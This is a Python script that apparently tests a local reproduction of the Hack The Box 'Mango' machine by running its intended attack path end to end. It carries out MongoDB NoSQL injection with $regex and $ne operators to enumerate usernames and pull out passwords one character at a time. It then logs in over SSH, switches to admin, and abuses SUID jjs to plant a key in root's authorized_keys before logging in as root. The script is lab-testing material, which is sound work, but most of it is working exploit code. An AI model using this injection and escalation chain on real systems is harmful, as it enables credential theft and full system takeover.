#!/usr/bin/env python3
import argparse
import http.client
import os
import re
import string
import subprocess
import sys
from pathlib import Path
from urllib.parse import urlencode, urlsplit


USERNAME_ALPHABET = string.ascii_lowercase
PASSWORD_ALPHABET = string.ascii_letters + string.digits + string.punctuation
NO_MATCH = "__ttp_no_matching_value__"


def parse_args():
    parser = argparse.ArgumentParser(description="Verify the complete Mango player path.")
    parser.add_argument("--target", default="http://127.0.0.1:18080")
    parser.add_argument("--host-header", default="staging-order.mango.ttp")
    parser.add_argument("--ssh-host", default="127.0.0.1")
    parser.add_argument("--ssh-port", type=int, default=18022)
    parser.add_argument("--root-key", required=True, help="Private key whose public half is installed by jjs")
    parser.add_argument("--timeout", type=float, default=5.0)
    parser.add_argument("--max-username-length", type=int, default=16)
    parser.add_argument("--max-password-length", type=int, default=64)
    return parser.parse_args()


def make_oracle(args):
    parsed = urlsplit(args.target)
    if parsed.scheme != "http" or not parsed.hostname:
        raise ValueError("The NoSQLi target must be an HTTP URL")
    connection = http.client.HTTPConnection(
        parsed.hostname,
        parsed.port or 80,
        timeout=args.timeout,
    )
    request_path = parsed.path or "/"

    def oracle(fields):
        body = urlencode(fields)
        connection.request(
            "POST",
            request_path,
            body=body,
            headers={
                "Host": args.host_header,
                "Content-Type": "application/x-www-form-urlencoded",
                "Connection": "keep-alive",
            },
        )
        response = connection.getresponse()
        status = response.status
        response.read()
        return status == 302

    return oracle, connection


def discover_usernames(oracle, max_length):
    found = set()

    def prefix_exists(prefix):
        return oracle({
            "username[$regex]": "^" + re.escape(prefix),
            "password[$ne]": NO_MATCH,
            "login": "login",
        })

    def exact_exists(username):
        return oracle({
            "username[$regex]": "^" + re.escape(username) + "$",
            "password[$ne]": NO_MATCH,
            "login": "login",
        })

    def walk(prefix):
        if exact_exists(prefix):
            found.add(prefix)
        if len(prefix) >= max_length:
            return
        for char in USERNAME_ALPHABET:
            candidate = prefix + char
            if prefix_exists(candidate):
                walk(candidate)

    for char in USERNAME_ALPHABET:
        if prefix_exists(char):
            walk(char)
    return found


def extract_password(username, oracle, max_length):
    def matches(pattern):
        return oracle({
            "username": username,
            "password[$regex]": pattern,
            "login": "login",
        })

    prefix = ""
    for _ in range(max_length + 1):
        if matches("^" + re.escape(prefix) + "$"):
            return prefix
        for char in PASSWORD_ALPHABET:
            candidate = prefix + char
            if matches("^" + re.escape(candidate)):
                prefix = candidate
                break
        else:
            raise RuntimeError("The password regex oracle stopped before an exact match")
    raise RuntimeError("The password exceeded the configured maximum length")


def ssh_password_command(args, username):
    return [
        "sshpass", "-e", "ssh",
        "-p", str(args.ssh_port),
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "NumberOfPasswordPrompts=1",
        "-o", "ConnectTimeout=5",
        username + "@" + args.ssh_host,
    ]


def ssh_root_command(args):
    return [
        "ssh",
        "-i", args.root_key,
        "-p", str(args.ssh_port),
        "-o", "IdentitiesOnly=yes",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "PreferredAuthentications=publickey",
        "-o", "PasswordAuthentication=no",
        "-o", "BatchMode=yes",
        "-o", "ConnectTimeout=5",
        "root@" + args.ssh_host,
        "id -u; cat /root/root.txt",
    ]


def verify_ssh_and_privilege_path(args, credentials, user_flag, root_flag):
    remote = (
        "script -q -c 'su - admin -c "
        "\"id -u; cat /home/admin/user.txt; "
        "jjs -scripting /tmp/mango-jjs-authorize-root.js\"' /dev/null"
    )
    env = os.environ.copy()
    env["SSHPASS"] = credentials["mango"]
    result = subprocess.run(
        ssh_password_command(args, "mango") + [remote],
        input=(credentials["admin"] + "\n").encode(),
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=60,
        env=env,
        check=False,
    )
    output = result.stdout.decode("utf-8", "replace")
    if result.returncode != 0:
        raise RuntimeError("SSH as mango followed by su to admin failed")
    if "4000000000" not in output:
        raise RuntimeError("The SSH session did not reach the expected admin UID")
    if user_flag not in output:
        raise RuntimeError("The admin session could not read the User Flag")
    if "authorized-key-installed" not in output:
        raise RuntimeError("SUID jjs did not write the attacker's key into root authorized_keys")

    root_result = subprocess.run(
        ssh_root_command(args),
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=20,
        check=False,
    )
    root_output = root_result.stdout.decode("utf-8", "replace")
    if root_result.returncode != 0:
        raise RuntimeError("SSH as root with the key installed by jjs failed")
    if not any(line.strip() == "0" for line in root_output.splitlines()):
        raise RuntimeError("The recovered SSH key did not reach UID 0")
    if root_flag not in root_output:
        raise RuntimeError("Root SSH session could not read the Root Flag")

    denied_env = os.environ.copy()
    denied_env["SSHPASS"] = credentials["admin"]
    denied = subprocess.run(
        ssh_password_command(args, "admin") + ["id -u"],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=15,
        env=denied_env,
        check=False,
    )
    if denied.returncode == 0:
        raise RuntimeError("The admin account unexpectedly accepted direct SSH login")


def main():
    args = parse_args()
    if not shutil_which("sshpass"):
        raise RuntimeError("sshpass is required for the external SSH player-path test")
    if not Path(args.root_key).is_file():
        raise RuntimeError("The root SSH private key generated by the test harness is missing")

    oracle, connection = make_oracle(args)
    try:
        usernames = discover_usernames(oracle, args.max_username_length)
        if usernames != {"admin", "mango"}:
            raise RuntimeError("Username regex enumeration did not recover the expected accounts")
        credentials = {
            username: extract_password(username, oracle, args.max_password_length)
            for username in sorted(usernames)
        }
    finally:
        connection.close()

    user_flag = Path("labs/htb-mango/flags/user.txt").read_text().strip()
    root_flag = Path("labs/htb-mango/flags/root.txt").read_text().strip()
    verify_ssh_and_privilege_path(args, credentials, user_flag, root_flag)
    print("Mango player path passed: NoSQLi -> SSH mango -> su admin -> SUID jjs writes authorized_keys -> SSH root")
    print("Direct SSH login as admin is correctly denied")


def shutil_which(command):
    from shutil import which
    return which(command)


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("Mango player path failed: " + str(exc), file=sys.stderr)
        raise
